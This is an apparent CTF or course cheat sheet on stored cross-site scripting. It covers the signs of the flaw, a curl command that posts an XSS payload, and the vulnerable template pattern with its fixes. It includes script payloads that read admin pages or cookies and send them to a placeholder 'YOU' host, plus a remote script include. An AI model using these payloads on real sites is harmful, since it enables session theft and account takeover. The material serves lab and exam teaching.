# Stored XSS

**Signs**: guestbook, comments, notes, bench log, profile fields, support tickets — stored and
rendered for others (often an admin or a bot). Hint "written once, read by all; what is read can run".

## Exploit
```bash
curl -s -d 'author=shift' --data-urlencode 'text=<img src=x onerror=grant()>' $T/log
```
Then load the page in a browser (or wait for the bot). **Every field** may be injectable (author,
title, email, filename, user-agent shown in admin logs).

## Typical goals
- Flag-granting helper on the page → call it (course `grant()`).
- Admin/bot visits → steal cookie or read admin-only pages → [cookie-theft](cookie-theft.md):
```html
<script>fetch('/admin').then(r=>r.text()).then(t=>fetch('http://YOU/?d='+btoa(t)))</script>
<img src=x onerror="fetch('http://YOU/?c='+document.cookie)">
```
- Admin performs actions for you (create user, change role) → [csrf](csrf.md).

Stored payloads may be truncated — use short ones (`<svg onload=grant()>`) or load a script
`<script src=//YOU/x.js></script>`.

Seen in: `xss2` (bench log, `author`/`text` rendered raw), DVWA "XSS (Stored)", Juice Shop.

## Why it happens
Same as reflected XSS, but the unencoded input is **saved** (comment, profile, log entry) and shown
to every visitor later — including admins/bots with privileged cookies.
```python
db.save(author=request.form["author"], text=request.form["text"])
# template: {{ entry.text | safe }}        ← rendered as HTML for everyone
```

## Fix
- Encode on output (auto-escaping, no `|safe`); if rich text is needed, sanitize with an allowlist
  sanitizer (DOMPurify / bleach).
- CSP, `HttpOnly` session cookies.

**Explain it (exam)**: "Stored XSS (CWE-79): the bench log stores `author`/`text` and renders them raw,
so our script runs in the admin's browser and sends us their cookie. Fix: output encoding/sanitization,
CSP, HttpOnly."
